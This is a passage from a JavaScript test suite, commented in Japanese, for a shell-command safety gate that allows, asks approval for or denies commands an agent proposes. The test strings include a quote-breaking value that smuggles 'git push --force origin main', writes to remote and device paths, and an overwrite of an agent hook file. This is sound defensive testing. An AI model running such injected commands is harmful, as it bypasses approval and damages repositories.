  for (const [shell, text] of [['bash', "echo x > '\\??\\UNC\\host\\share\\x'"], ['bash', "cat '\\??\\Volume{00000000-0000-0000-0000-000000000000}\\x'"], ['bash', "rm '\\??\\pipe\\x'"],
    ['bash', 'echo x > "\\??\\GLOBALROOT\\Device\\x"'], ['bash', "curl --output='\\??\\UNC\\host\\share\\x' https://example.com/x"], ['bash', "cp a '\\??/UNC/host/share/x'"],
    ['powershell', "Set-Content -Path '\\??\\UNC\\host\\share\\x' -Value x"], ['powershell', 'Set-Content -Path:\\??\\UNC\\host\\share\\x -Value x'], ['powershell', "Remove-Item a,'\\??\\UNC\\host\\share\\x'"],
    ['cmd', 'type \\??\\UNC\\host\\share\\x'], ['cmd', 'echo x> "\\??\\Volume{0}\\x"']]) {
    assert.ok(marks(text, shell).has(MARKS.remote), `[${shell}] ${text}`);
  }
  // 後ろがドライブの形は、細かい判定が \\?\ と同じ場所として書き込み先を確かめる（印にしない）。
  for (const [shell, text] of [['bash', "echo x > '\\??\\C:\\work\\x'"], ['bash', "rm '\\??\\c:/work/x'"], ['powershell', "Set-Content -Path '\\??\\C:\\work\\x' -Value x"], ['cmd', 'type \\??\\C:\\work\\x'],
    // / で始まる /??/（bash の glob の形）と、語の途中の \??\ は見ない。
    ['bash', 'rm /??/x'], ['bash', 'ls a\\??\\b'], ['bash', 'echo a??b']]) {
    assert.ok(!marks(text, shell).has(MARKS.remote), `[${shell}] ${text}`);
  }
  // \\?\ の時と同じく、危険な語の組と一緒の時だけ承認になる。
  for (const prefix of ['\\??\\', '\\\\?\\']) {
    assertGated('bash', `rm '${prefix}UNC\\host\\share\\x'`);
    assertGated('powershell', `Remove-Item '${prefix}UNC\\host\\share\\x'`);
    assertGated('bash', `echo x > '${prefix}Volume{00000000-0000-0000-0000-000000000000}\\tools\\agent-hook.mjs'`, { product: PRODUCT });
    assertNone('bash', `cat '${prefix}UNC\\host\\share\\x'`);
  }
  assertNone('bash', "rm '\\??\\C:\\Windows\\Temp\\x'");
});

// PowerShell の、名前がファイルの場所の変数への代入は、細かい判定が代入先を 1 つずつ書き込み先にする。空白を挟まなければ 1 語にいくつも書けるので、
// 語の中の数も大きさの見積もりに入れる（入れないと、1 語に約 1,900 個の形が見積もりの上では 1 語で、cd を 5 回付けると細かい判定に 35〜55 秒かかった）。
// bash・cmd の読み方でも、引用やヒアドキュメントで書いたスクリプトを PowerShell へ渡す形（入力に pwsh・powershell の字がある）では数える（同じ形で 34 秒かかった）。
test('大きさの見積もり: 名前がファイルの場所の PowerShell の変数の語（${C:a}・$C:a・${FileSystem::…}）を、1 語の中の数だけ語に数える（PowerShell の読み方と、入力に pwsh・powershell のある bash・cmd の読み方。ファイルでない変数は数えない）', () => {
  const words = (text, shell) => sizeOf(text, { shell }).words;
  // 1 語の中の変数の語の数だけ増える（語の位置でも、リダイレクトの行き先でも、引用符の中でも）。
  for (const [filed, plain, added] of [['${C:a},${C:b},${C:c}=1,2,3', '${x},${y},${z}=1,2,3', 3], ['$C:a,$C:b=1,2', '$x,$y=1,2', 2], ['echo x > ${C:a}${C:b}', 'echo x > ${x}${y}', 2],
    ['"${C:a} ${C:b}"', '"${x} ${y}"', 2], ["${FileSystem::C:\\w\\a.txt} = 'x'", "${global:x} = 'x'", 1]]) {
    assert.equal(words(filed, 'powershell'), words(plain, 'powershell') + added, `${filed} と ${plain}`);
  }
  // bash・cmd の読み方では、PowerShell を起こさない入力では数えない（bash の ${v:-x} を語に足さない）。
  assert.equal(words('${C:a},${C:b},${C:c}=1,2,3', 'bash'), words('${x},${y},${z}=1,2,3', 'bash'));
  assert.equal(words('echo ${C:-a} ${D:-b}', 'bash'), 3);
  assert.equal(words('echo ${C:a} ${C:b}', 'cmd'), words('echo ${x} ${y}', 'cmd'));
  // 入力に pwsh・powershell の字がある時は、引用したスクリプトの中と、ヒアドキュメントの本文の中の数を数える。
  for (const [shell, filed, plain, added] of [['bash', "pwsh -Command '${C:a},${C:b},${C:c}=1,2,3'", "pwsh -Command '${x},${y},${z}=1,2,3'", 3], ['bash', 'powershell.exe -c "\\${C:a} = 1"', 'powershell.exe -c "\\${x} = 1"', 1],
    ['bash', "PWSH -c '$C:a,$C:b=1,2'", "PWSH -c '$x,$y=1,2'", 2], ['bash', "pwsh -Command - <<'EOF'\n${C:a},${C:b}=1,2\nEOF", "pwsh -Command - <<'EOF'\n${x},${y}=1,2\nEOF", 2],
    ['cmd', 'powershell -Command "${C:a},${C:b}=1,2"', 'powershell -Command "${x},${y}=1,2"', 2], ['bash', "bash -c 'pwsh -c \"\\${C:a} = 1\"'", "bash -c 'pwsh -c \"\\${x} = 1\"'", 1]]) {
    assert.equal(words(filed, shell), words(plain, shell) + added, `[${shell}] ${filed} と ${plain}`);
  }
  assert.equal(words("bash -c 'echo ${C:-a} ${D:-b}'", 'bash'), 3, 'PowerShell を起こさない入れ子は数えない');
  // 日常の形（普通の変数・$env:・scope つき・読むだけ）の語の数は、今までどおり。
  for (const [text, count] of [['$x = 1', 3], ["$env:FOO = 'x'", 3], ["${env:FOO} = 'x'", 3], ['$global:x = 1', 3], ['Get-Content $path | Select-Object -First 5', 5], ['"$($x.Name): $y"', 3],
    ['Set-Content -Path $out -Value $text', 5]]) {
    assert.equal(words(text, 'powershell'), count, text);
  }
  // 1 語に並べた数が、1 段の語の上限（150）ちょうどまでは打ち切らず、超えると「長すぎて判定できない」（対話では ask・無人では deny）。
  const many = count => `${'${C:a},'.repeat(count - 1)}\${C:a}=1`;
  const inside = sizeOf(many(149), { shell: 'powershell' });
  assert.equal(inside.wordsPerSegment, LIMITS.wordsPerSegment, JSON.stringify(inside));
  assert.equal(limitOf(inside), null);
  assert.equal(gateOf(many(149), { shell: 'powershell' }).oversize, false);
  const over = gateOf(many(150), { shell: 'powershell' });
  assert.equal(over.oversize, true, show(over));
  assert.equal(over.limit, 'wordsPerSegment');
  assert.equal(over.action, 'ask');
  assert.equal(gateOf(many(150), { shell: 'powershell', unattended: true }).action, 'deny');
  assert.equal(gateOf(many(150), { shell: 'bash' }).oversize, false, 'bash の読み方では 1 語のまま');
});

// ---- cmd の読み直し（要件 2026-12-17「cmd.exe を通る入口で起こすコマンドの引数に、cmd が読み直す字がある時は、安全確認で止める」）----
// OS と入口の PC かを引数で渡す（実際の PATH・Volta に頼らない。Linux・macOS の CI でも同じ結果）。
const REAL_NODE = 'C:\\Program Files\\nodejs\\node.exe';
// calls: 入口の PC かを調べる関数（と python などの名前を調べる関数）が呼ばれた回数。
function entryOf(platform, machine, { shimmed = () => false } = {}) {
  const entry = { platform, execPath: REAL_NODE, calls: 0, entryMachine: () => { entry.calls += 1; return machine; }, shimmed: name => { entry.calls += 1; return shimmed(name); } };
  return entry;
}
const REREAD_SHELLS = ['bash', 'powershell'];
const REREAD_CASES = [[null, false], [null, true], [{ frozen: [] }, false], [{ frozen: [] }, true]];
// bash と PowerShell の読み方、案件ありと無し、対話と無人の全部で同じ判定か。expected: 'deny' か、{ talk, alone }。
function assertReread(text, expected, { shells = REREAD_SHELLS, machine = true } = {}) {
  for (const shell of shells) for (const [product, unattended] of REREAD_CASES) {
    const result = gateOf(text, { shell, product, unattended, cmdEntry: entryOf('win32', machine) });
    const want = typeof expected === 'string' ? expected : unattended ? expected.alone : expected.talk;
    assert.equal(result.action, want, `[${shell}・${product ? '案件' : '案件でない'}・${unattended ? '無人' : '対話'}] ${text} → ${show(result)}`);
    assert.equal(result.kind, 'cmd-reread', `${text}: 判定の種類`);
    assert.ok(result.marks.includes(MARKS.reread), `${text}: 印「cmd の読み直し」が付く`);
  }
}
const QUOTE_BREAK = 'a" & git push --force origin main & rem "b';
const REREAD_VISIBLE = [
  `node tools/harness.mjs log --summary '${QUOTE_BREAK}'`,
  `node tools/harness.mjs intake brief set --id r1 --item purpose --quote '${QUOTE_BREAK}'`,
  `node tools/harness.mjs intake answer --id r1 --question Q-01 --answer '${QUOTE_BREAK}'`,
  "node tools/harness.mjs log --summary 'see %OS% and %CD%'", "node tools/harness.mjs log --summary 'a>made-by-cmd.txt'", "node tools/harness.mjs log --summary 'R&D'",
  "node tools/harness.mjs log --summary 'a|b'", "node tools/harness.mjs log --summary 'a^b'", `node tools/harness.mjs log --summary 'say "x"'`,
  "node tools/harness.mjs log --summary '1 行目\n2 行目'", `node x.mjs 'a"' 'b & echo x'`, 'node -e "a && b"',
];
const REREAD_ELSEWHERE = [
  "env node x.mjs 'a&b'", "timeout 60 node x.mjs 'a&b'", "nohup node x.mjs 'a&b'", "winpty node x.mjs 'a&b'", "npx node x.mjs 'a&b'", "cmd /c node x.mjs 'a&b'", "volta run node x.mjs 'a&b'",
  "echo x | xargs node x.mjs 'a&b'", "if true; then node x.mjs 'a&b'; fi", "for i in 1; do node x.mjs 'a&b'; done", `bash -c 'node x.mjs "a&b"'`, "node.exe x.mjs 'a&b'", "./node x.mjs 'a&b'",
  `"C:\\Program Files\\Volta\\node.exe" x.mjs 'a&b'`, "'/c/Program Files/Volta/node' x.mjs 'a&b'", "& node x.mjs 'a&b'", "Start-Process node -ArgumentList 'a&b'", "npm --version 'a&b'", "npx x 'a>b'",
  "git commit -m 'R&D' && node --test",
];
const REREAD_HIDDEN = [`X='abc'; node x.mjs "$X"`, 'node x.mjs "$(cat a.txt)"', "$x = 'abc'; node x.mjs $x"];
const before = (text, options) => gateOf(text, options);

test('cmd の読み直し AC-01: 入口の PC（win32）では、入口の名前のある入力の値に cmd が読み直す字があれば、危険な語が無くても、対話でも無人でも拒否', () => {
  for (const text of REREAD_VISIBLE) assertReread(text, 'deny');
});

test('cmd の読み直し AC-02: 入口の名前が段の先頭に無い形（前置きの語の後ろ・制御の構文の中・引用の中・パス付き・別の段）も、同じ条件で拒否', () => {
  for (const text of REREAD_ELSEWHERE) assertReread(text, 'deny');
});

test('cmd の読み直し AC-03: 値の見えない形（変数の展開・コマンドの置換・$\'…\'）は、対話は承認の問い・無人は拒否', () => {
  for (const text of REREAD_HIDDEN) assertReread(text, { talk: 'ask', alone: 'deny' });
  assertReread("node x.mjs $'a\\x26b'", { talk: 'ask', alone: 'deny' }, { shells: ['bash'] });
  // 代入の値に見える字がある時は、見える字として拒否（止める側。値は語として読める）。
  assertReread(`X='a&b'; node x.mjs "$X"`, 'deny');
  assertReread("$x = 'a&b'; node x.mjs $x", 'deny', { shells: ['powershell'] });
  // 印の付かない、値の見えない渡し方: PowerShell の読み方で入口の名前のコマンドの引数の位置にある ( … ) と、xargs で入口の名前のコマンドへ渡す引数。
  const parens = ["node x.mjs ('a'+[char]38+'b')", 'node x.mjs (Get-Content f -Raw)', 'npm run build -- (Get-Content args.txt)', "& node x.mjs ('a'+[char]38+'b')"];
  for (const text of parens) assertReread(text, { talk: 'ask', alone: 'deny' }, { shells: ['powershell'] });
  const piped = ['cat a.txt | xargs node x.mjs', 'cat a.txt | xargs -I{} node x.mjs {}', 'git ls-files | xargs npx prettier --check', 'cat a.txt | /usr/bin/xargs node x.mjs'];
  for (const text of piped) assertReread(text, { talk: 'ask', alone: 'deny' });
  for (const text of [...parens, ...piped]) {
    assert.equal(gateOfShells(text, { cmdEntry: entryOf('win32', true) }).action, 'ask', `[3 つの強い方・対話] ${text}`);
    assert.equal(gateOfShells(text, { unattended: true, cmdEntry: entryOf('win32', true) }).action, 'deny', `[3 つの強い方・無人] ${text}`);
    // 既定（入口を渡さない）・win32 でない OS・実体の PC では、今までと同じ判定。
    for (const shell of ['bash', 'powershell', 'cmd']) for (const [product, unattended] of REREAD_CASES) {
      const plain = before(text, { shell, product, unattended });
      for (const cmdEntry of [entryOf('linux', true), entryOf('darwin', true), entryOf('win32', false)]) assert.deepEqual(gateOf(text, { shell, product, unattended, cmdEntry }), plain, `[${cmdEntry.platform}・${shell}] ${text}`);
    }
  }
  // 入口の名前の語が同じ段に無い ( … ) と xargs、実体の node の絶対パスで呼ぶ形、日常の形は、入口の PC でも今までどおり。
  const same = ['if (Test-Path x) { node tools/harness.mjs check }', 'Write-Output (Get-Date); node tools/harness.mjs check', 'git ls-files | xargs wc -l', 'git ls-files | xargs grep -l harness',
    `& '${REAL_NODE}' x.mjs (Get-Content f -Raw)`, `cat a.txt | xargs '${REAL_NODE}' x.mjs`, 'node tools/harness.mjs check', 'npm run harness:check', 'node --test tests/x.test.mjs 2>&1 | tail -20', "git commit -m 'R&D notes'"];
  for (const text of same) for (const shell of ['bash', 'powershell', 'cmd']) for (const [product, unattended] of REREAD_CASES) {
    assert.deepEqual(gateOf(text, { shell, product, unattended, cmdEntry: entryOf('win32', true) }), before(text, { shell, product, unattended }), `[${shell}] ${text}`);
  }
  for (const text of ['node tools/harness.mjs check', 'npm run harness:check', 'node --test tests/x.test.mjs 2>&1 | tail -20', "git commit -m 'R&D notes'"]) {
    assert.equal(gateOfShells(text, { cmdEntry: entryOf('win32', true) }).action, 'none', text);
  }
});

test('cmd の読み直し AC-04: 字の無い値・% が 1 つだけの値・シェルが読む字・入口の名前の無い入力は今までどおりで、実体の node の絶対パスで呼ぶ形は none', () => {
  const same = ["node tools/harness.mjs log --summary '売上の集計を直した'", "node tools/harness.mjs log --summary 'a (b) c! d;e=f'", `node tools/harness.mjs log --summary "it's ok"`,
    "node tools/harness.mjs log --summary '売上 50% 増'", 'node --test tests/x.test.mjs 2>&1 | tail -20', 'npm run harness:check && node tools/harness.mjs context', 'node scripts/x.mjs > out.txt',
    "git commit -m 'R&D'", "echo 'a&b'", 'npm run harness:check', "git push --force origin main; echo 'a&b'"];
  for (const text of same) for (const shell of REREAD_SHELLS) for (const [product, unattended] of REREAD_CASES) {
    const entry = entryOf('win32', true);
    assert.deepEqual(gateOf(text, { shell, product, unattended, cmdEntry: entry }), before(text, { shell, product, unattended }), `[${shell}] ${text}`);
  }
  // 実体の node の絶対パス（\ と /、Git Bash の /c/…、.exe の有無、PowerShell の & '場所'）。空白のあるパスでも入口の名前にしない。
  const real = [[`'${REAL_NODE}' tools/harness.mjs log --summary 'R&D'`, REREAD_SHELLS], [`'C:/Program Files/nodejs/node.exe' tools/harness.mjs log --summary 'R&D'`, REREAD_SHELLS],
    [`'/c/Program Files/nodejs/node' tools/harness.mjs log --summary 'R&D'`, ['bash']], [`"C:/program files/NODEJS/node.exe" tools/harness.mjs log --summary 'R&D'`, REREAD_SHELLS],
    [`& '${REAL_NODE}' tools/harness.mjs log --summary 'R&D'`, ['powershell']]];
  for (const [text, shells] of real) for (const shell of shells) for (const [product, unattended] of REREAD_CASES) {
    assert.equal(gateOf(text, { shell, product, unattended, cmdEntry: entryOf('win32', true) }).action, 'none', `[${shell}] ${text}`);
  }
  assert.equal(gateOfShells(`'C:/Program Files/nodejs/node.exe' tools/harness.mjs log --summary 'R&D'`, { cmdEntry: entryOf('win32', true) }).action, 'none', '3 つの読み方の強い方でも none');
  // 実体の場所に似た別の場所（後ろに続きがある・別のフォルダー）は入口の名前のまま。
  assertReread(`'C:/Program Files/nodejs/node.exe.cmd' x.mjs 'a&b'`, 'deny');
  assertReread(`'C:/Program Files/Volta/node.exe' x.mjs 'a&b'`, 'deny');
});

test('cmd の読み直し AC-05: win32 でない OS では判定が直す前と同じで、調べる関数を 1 回も呼ばない。win32 で実体の PC では .cmd・.bat で終わる語のある形だけが拒否', () => {
  const all = [...REREAD_VISIBLE, ...REREAD_ELSEWHERE, ...REREAD_HIDDEN, "node x.mjs $'a\\x26b'"];
  for (const platform of ['linux', 'darwin']) for (const text of all) for (const shell of ['bash', 'powershell', 'cmd']) for (const [product, unattended] of REREAD_CASES) {
    const entry = entryOf(platform, true);
    assert.deepEqual(gateOf(text, { shell, product, unattended, cmdEntry: entry }), before(text, { shell, product, unattended }), `[${platform}・${shell}] ${text}`);
    assert.deepEqual(gateOfShells(text, { product, unattended, cmdEntry: entry }), gateOfShells(text, { product, unattended }), `[${platform}・3 つの強い方] ${text}`);
    assert.equal(entry.calls, 0, `[${platform}] ${text}: 調べる関数を呼ばない`);
  }
  // 実体の PC: bash・PowerShell・cmd の読み方と 3 つの強い方のどれでも、直す前と同じ（npm・npx の形も）。
  for (const text of all) for (const [product, unattended] of REREAD_CASES) {
    for (const shell of ['bash', 'powershell', 'cmd']) assert.deepEqual(gateOf(text, { shell, product, unattended, cmdEntry: entryOf('win32', false) }), before(text, { shell, product, unattended }), `[実体・${shell}] ${text}`);
    assert.deepEqual(gateOfShells(text, { product, unattended, cmdEntry: entryOf('win32', false) }), gateOfShells(text, { product, unattended }), `[実体・3 つの強い方] ${text}`);
  }
  // .cmd・.bat で終わる語は、入口の PC かを調べずに拒否。
  for (const text of ["foo.cmd 'a&b'", "C:/x/run.BAT 'a>b'"]) {
    assertReread(text, 'deny', { machine: false });
    const entry = entryOf('win32', false);
    assert.equal(gateOfShells(text, { cmdEntry: entry }).action, 'deny', text);
    assert.equal(entry.calls, 0, `${text}: 入口の PC かを調べない`);
  }
  // cmd の読み方だけの道具でも、二重引用の値の字で拒否。
  assert.equal(gateOf('node x.mjs "a&b"', { shell: 'cmd', cmdEntry: entryOf('win32', true) }).action, 'deny');
});

test('cmd の読み直し: 調べる順は字 → 入口の名前 → 入口の PC。字の無い入力と名前の無い入力では入口の PC かを調べず、3 つの読み方でも調べるのは 1 回まで（AC-11）', () => {
  for (const text of ['node --test tests/x.test.mjs 2>&1 | tail -20', "git commit -m 'R&D'", "echo 'a&b' | cat", 'npm run harness:check']) {
    const entry = entryOf('win32', true);
    gateOfShells(text, { cmdEntry: entry });
    assert.equal(entry.calls, 0, text);
  }
  const entry = entryOf('win32', true);
  assert.equal(gateOfShells("node x.mjs 'a&b' && npm run build && npx x", { cmdEntry: entry }).action, 'deny');
  assert.equal(entry.calls, 1, '3 つの読み方で 1 回だけ');
  // python などの名前は、入口の PC で、調べる関数が入口と答えた時だけ入口の名前。
  assert.equal(gateOf("python x.py 'a&b'", { cmdEntry: entryOf('win32', true) }).action, 'none');
  assert.equal(gateOf("python x.py 'a&b'", { cmdEntry: entryOf('win32', true, { shimmed: name => name === 'python' }) }).action, 'deny');
  // 調べる関数が例外を出した時は入口（止める側）。
  assert.equal(gateOf("node x.mjs 'a&b'", { cmdEntry: { platform: 'win32', execPath: REAL_NODE, entryMachine: () => { throw new Error('x'); } } }).action, 'deny');
});

test('cmd の読み直し: 大きさの上限の外でも、入口の PC で見える字があれば対話でも拒否（字数の上限の外は入力の文字列の字で見る）', () => {
  const segments = `node x.mjs 'a&b'${'; true'.repeat(250)}`;
  assert.equal(gateOf(segments).action, 'ask');
  const over = gateOf(segments, { cmdEntry: entryOf('win32', true) });
  assert.equal(over.action, 'deny', show(over));
  assert.equal(over.oversize, true);
  assert.match(over.reason, /長すぎて判定できない/);
  assert.match(over.reason, /cmd\.exe/);
  const long = `node x.mjs 'a&b' ${'a '.repeat(LIMITS.chars / 2)}`;
  assert.equal(gateOf(long).action, 'ask');
  assert.equal(gateOf(long, { cmdEntry: entryOf('win32', true) }).action, 'deny');
  assert.deepEqual(gateOf(long, { cmdEntry: entryOf('win32', false) }), gateOf(long));
  assert.deepEqual(gateOf(`echo ${'a '.repeat(LIMITS.chars / 2)}`, { cmdEntry: entryOf('win32', true) }), gateOf(`echo ${'a '.repeat(LIMITS.chars / 2)}`));
});

test('cmd の読み直し: とても長い入力でも短い時間で終わる（入口の PC。語が全部ちがう入口の名前の候補の形）', () => {
  // 字数の上限の内側（語の数の上限の外）。語を 1 つずつ入口の名前かを確かめる形。
  const names = Array.from({ length: 1700 }, (_, index) => `d${index}/node`).join(' ');
  const text = `echo 'a&b' ${names}`;
  assert.ok(text.length <= LIMITS.chars, String(text.length));
  const started = performance.now();
  const result = gateOfShells(text, { cmdEntry: entryOf('win32', true) });
  const elapsed = performance.now() - started;
  assert.equal(result.action, 'deny', show(result));
  assert.ok(elapsed < 2000, `${Math.round(elapsed)} ms`);
});

test('cmd の読み直し AC-08: 理由の文に、入口で起きる事・当たった字・直し方が入る（node だけの時は実体の node で呼び直す形、npm・.cmd の時は行に書かない形、記録のコマンドは文を変えずに渡す事）', () => {
  const reasonOf = (text, options = {}) => gateOf(text, { cmdEntry: entryOf('win32', true), ...options }).reason;
  const node = reasonOf("node scripts/x.mjs --json '{\"a\":1}' 'R&D'");
  assert.match(node, /cmd\.exe を通る入口/);
  assert.ok(node.includes('" &'), node);
  assert.ok(node.includes("bash: 'C:/Program Files/nodejs/node.exe' …"), node);
  assert.ok(node.includes(`PowerShell: & '${REAL_NODE}' …`), node);
  assert.doesNotMatch(node, /人の言葉/);
  assert.doesNotMatch(node, /コマンドの行に書かず/);
  for (const text of ["npm run test -- --grep 'a|b'", "npx eslint --rule '{\"semi\": 1}' src", "foo.cmd 'a&b'"]) {
    const reason = reasonOf(text);
    assert.match(reason, /字のある引数をコマンドの行に書かず、設定のファイルに書くか、ファイルで渡してください/, text);
    assert.doesNotMatch(reason, /実体の node の場所で呼び直せば/, text);
  }
  assert.match(reasonOf("node x.mjs 'a%b%c'"), /%（2 つ以上）/);
  assert.match(reasonOf("node x.mjs 'a\nb'"), /改行（LF）/);
  // 値の見えない形: 当たった字の代わりに、値が見えない事を書く。
  const hidden = reasonOf('node x.mjs "$X"');
  assert.match(hidden, /値の見えない書き方/);
  assert.match(hidden, /承認を求めます/);
  assert.match(reasonOf('node x.mjs "$X"', { unattended: true }), /無人の実行では止めます/);
  // 記録のコマンド: 文を変えずに渡す事。答えをファイルで渡す入口がある時は、その入口を、実体の node で呼び直す形より先に示す。
  const answer = "node tools/harness.mjs intake answer --id r1 --question Q-01 --answer '売上は \"純額\" です'";
  const withFile = reasonOf(answer);
  assert.match(withFile, /字を削らず、言い換えずに、そのまま渡してください/);
  assert.match(withFile, /intake answer --id <依頼> --file/);
  assert.match(withFile, /intake brief set --id <依頼> --file docs\/product\/intake\/<依頼>\/answers\.json/);
  assert.ok(withFile.indexOf('--file') < withFile.indexOf('実体の node の場所で呼び直せば'), withFile);
  // 入口が無い時は、実体の node で呼び直す形だけ。
  const withoutFile = reasonOf(answer, { answerFile: false });
  assert.match(withoutFile, /字を削らず、言い換えずに、そのまま渡してください/);
  assert.doesNotMatch(withoutFile, /--file/);
  assert.match(withoutFile, /実体の node の場所で呼び直せば/);
  // ファイルで渡す入口の無い記録のコマンド（log --summary）は、文を変えずに渡す事と実体の node で呼び直す形。
  const log = reasonOf("node tools/harness.mjs log --summary 'R&D'");
  assert.match(log, /字を削らず、言い換えずに、そのまま渡してください/);
  assert.doesNotMatch(log, /--file/);
  assert.match(log, /実体の node の場所で呼び直せば/);
  // 理由の文の直し方（実体の node で呼び直した形）は、入口の PC でも止まらない。
  assert.equal(gateOf("'C:/Program Files/nodejs/node.exe' tools/harness.mjs log --summary 'R&D'", { cmdEntry: entryOf('win32', true) }).action, 'none');
  assert.equal(gateOf("node tools/harness.mjs intake answer --id r1 --file docs/product/intake/r1/answers.json", { cmdEntry: entryOf('win32', true) }).action, 'none');
  // 入口の名前と字の位置で選ぶ案内（拒否は変わらない）。
  const SPLIT = /コマンドを分けて 1 つずつ実行すれば通ります/;
  const TEXT = /文言をコマンドの行に書かずにファイルで渡してください（git commit -F ファイル/;
  // 入口の名前が文言の中にあるだけの形: 文言をファイルで渡す案内。
  for (const text of ["git commit -m 'node の R&D'", `git commit -m "$(cat <<'EOF'\nnode と npm の R&D を直した\nEOF\n)"`]) {
    for (const shell of text.includes('EOF') ? ['bash'] : REREAD_SHELLS) {
      const result = gateOf(text, { shell, cmdEntry: entryOf('win32', true) });
      assert.equal(result.action, 'deny', `[${shell}] ${text}: ${show(result)}`);
      assert.match(result.reason, TEXT, `[${shell}] ${text}`);
      assert.doesNotMatch(result.reason, SPLIT, `[${shell}] ${text}`);
    }
  }
  // 入口の名前のコマンドと、字のあるコマンドが別の段にある形: 分けて実行する案内。
  for (const text of ['date +%Y%m%d && node x', "git commit -m 'R&D' && node --test"]) {
    for (const shell of REREAD_SHELLS) {
      const result = gateOf(text, { shell, cmdEntry: entryOf('win32', true) });
      assert.equal(result.action, 'deny', `[${shell}] ${text}: ${show(result)}`);
      assert.match(result.reason, SPLIT, `[${shell}] ${text}`);
      assert.doesNotMatch(result.reason, TEXT, `[${shell}] ${text}`);
    }
  }
  // 入口の名前のコマンドの引数に字がある形には、どちらの案内も足さない。値の見えない形にも足さない。
  for (const text of ["node x.mjs 'a&b'", 'node x.mjs "$X"']) {
    assert.doesNotMatch(reasonOf(text), SPLIT, text);
    assert.doesNotMatch(reasonOf(text), TEXT, text);
  }
  // 字数の上限の外（位置を読めない）は、両方を短く書く。
  const long = reasonOf(`node x.mjs 'a&b' ${'a '.repeat(LIMITS.chars / 2)}`);
  assert.match(long, SPLIT);
  assert.match(long, TEXT);
  // 値の見えない渡し方の理由の文に、PowerShell の ( ) と xargs がある。
  assert.match(reasonOf('cat a.txt | xargs node x.mjs'), /PowerShell の \( \) の式・xargs で渡す引数/);
});

test('cmd の読み直し: 理由の文の直し方は、案内どおりに打った形が入口の PC で通る物だけ（分ければ通る形に実体の node の場所を出さず、実体の node の場所は入口のコマンドの引数に字がある時だけ最後に示す）', () => {
  const gate = (text, options = {}) => gateOf(text, { cmdEntry: entryOf('win32', true), ...options });
  const REAL = /実体の node の場所で呼び直せば/;
  const SPLIT = /コマンドを分けて 1 つずつ実行すれば通ります（変数（\$X など）を使わず、値を直に書く。後ろに grep などをつながない）。/;
  const DIRECT = /変数や置換を使わず、値を直に書けば通ります/;
  const PERMISSION = /案件の許可の設定によっては承認を求められます/;
  // 変数の代入の後に、記録のコマンドと grep を改行でつないだ 1 回の入力（入口の名前のコマンドに字は無く、grep の引数に字がある）。
  const steps = ['node tools/harness.mjs intake brief set --id r1 --file docs/product/intake/r1/answers.json', 'node tools/harness.mjs intake brief show --id r1',
    'node tools/harness.mjs decision add --title "範囲" --quote "売上は純額で見る"'];
  const joined = ['I=r1', 'D=docs/product/intake/r1', 'node tools/harness.mjs intake brief set --id $I --file $D/answers.json | grep -c ok',
    `node tools/harness.mjs intake brief show --id $I | grep -A8 '"gaps"'`, steps[2]].join('\n');
  for (const unattended of [false, true]) {
    const result = gate(joined, { unattended });
    assert.equal(result.action, 'deny', show(result));
    assert.match(result.reason, SPLIT);
    assert.doesNotMatch(result.reason, REAL, '分ければ通る形に、実体の node の場所を出さない');
    assert.doesNotMatch(result.reason, PERMISSION);
  }
  // 案内どおり（1 つずつ、値を直に書き、後ろに grep をつながない）に打った形は、入口の PC でも止まらない。
  for (const text of steps) for (const shell of REREAD_SHELLS) assert.equal(gate(text, { shell }).action, 'none', `[${shell}] ${text}`);
  assert.equal(gateOfShells(steps[0], { cmdEntry: entryOf('win32', true) }).action, 'none');
  // 案内の括弧の中を守らない形（分けただけ）は通らない: 変数のままは承認の問い、後ろの grep の引数に字があるままは拒否。
  assert.equal(gate('node tools/harness.mjs intake brief show --id $I').action, 'ask');
  assert.equal(gate(`node tools/harness.mjs intake brief show --id r1 | grep -A8 '"gaps"'`).action, 'deny');
  for (const text of ['date +%Y%m%d && node x', "git commit -m 'R&D' && node --test"]) {
    assert.match(gate(text).reason, SPLIT, text);
    assert.doesNotMatch(gate(text).reason, REAL, text);
  }
  for (const text of ['node x', 'node --test', 'date +%Y%m%d', "git commit -m 'R&D'"]) assert.equal(gate(text).action, 'none', text);
  // 値の見えない書き方だけで止まる・承認を求める時: 値を直に書けば通る事を言い、実体の node の場所を出さない。
  for (const text of [...REREAD_HIDDEN, 'cat a.txt | xargs node x.mjs']) for (const unattended of [false, true]) {
    const result = gate(text, { unattended });
    assert.equal(result.action, unattended ? 'deny' : 'ask', text);
    assert.match(result.reason, DIRECT, text);
    assert.doesNotMatch(result.reason, REAL, text);
  }
  for (const text of [`node x.mjs "abc"`, "node x.mjs 'abc'", 'node x.mjs abc']) assert.equal(gate(text).action, 'none', text);
  // 入口の名前が文言の中にあるだけの形: 実体の node の場所で呼び直しても変わらないので出さない。
  assert.doesNotMatch(gate("git commit -m 'node の R&D'").reason, REAL);
  // 入口のコマンドの引数そのものに字がある時だけ、実体の node の場所を最後に示し、承認を求められうる事を添える。分ければ通るとは言わない。
  const same = ["node x.mjs 'a&b'", "node tools/harness.mjs log --summary 'R&D'", `node tools/harness.mjs intake answer --id r1 --question Q-01 --answer '売上は "純額" です'`,
    "node x.mjs 'a&b' && git status"];
  for (const text of same) {
    const { reason } = gate(text);
    assert.match(reason, REAL, text);
    assert.match(reason, PERMISSION, text);
    assert.doesNotMatch(reason, /1 つずつ実行すれば通ります/, text);
    const at = reason.search(REAL);
    for (const earlier of ['そのまま渡してください', '--file']) assert.ok(reason.indexOf(earlier) < at, `${text}: 実体の node の場所は最後`);
    assert.ok(reason.endsWith(`PowerShell: & '${REAL_NODE}' …。`), reason);
  }
  // 分けただけでは通らない形（分けた後の 1 つに字が残る）は、分けても止まる。
  assert.equal(gate("node x.mjs 'a&b'").action, 'deny');
});

// ---- 日本語の名前だけを理由に「文字の揺れ」の印にしない ----
// 名前の字（ひらがな・カタカナ・漢字と ー・々 など。NAME_RANGES）だけが理由の語は、段のプログラムより後ろの、閉じた形の引数の時だけ印にしない。
// 危険なコマンドは、判定に渡す文字列としてだけ扱う（実行しない）。
const NAME_SHELLS = ['bash', 'powershell', 'cmd'];
const nameMarks = (text, shell = 'bash') => scanCommand(text, { shell }).marks;
// 名前の字の並びを英字の名前（abc）に置き換えた、同じ形。
const NAME_RUN = new RegExp(`[${NAME_RANGES.map(([from, to]) => `\\u${from.toString(16).padStart(4, '0')}-\\u${to.toString(16).padStart(4, '0')}`).join('')}]+`, 'g');
const asciiForm = text => text.replace(NAME_RUN, 'abc');
// 普段の形のうち、今まで日本語の名前だけが理由で承認になっていて、通るようになる形（24 形）。
const NAME_PASSING = [
